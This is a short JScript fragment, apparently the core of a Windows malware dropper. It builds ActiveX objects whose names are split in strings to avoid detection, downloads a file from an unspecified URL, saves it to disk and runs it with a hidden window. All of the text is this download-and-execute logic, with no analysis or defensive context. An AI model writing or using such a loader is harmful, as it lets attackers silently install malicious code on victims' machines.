var http = new ActiveXObject("MSXML2." + "XMLHTTP");
var stream = new ActiveXObject(["ADODB", "Stream"].join("."));
var shell = new ActiveXObject(`WScript.${"Shell"}`);
http.open("GET", url, false);
http.send();
stream.Write(http.ResponseBody);
stream.SaveToFile(path, 2);
shell.Run(path, 0);
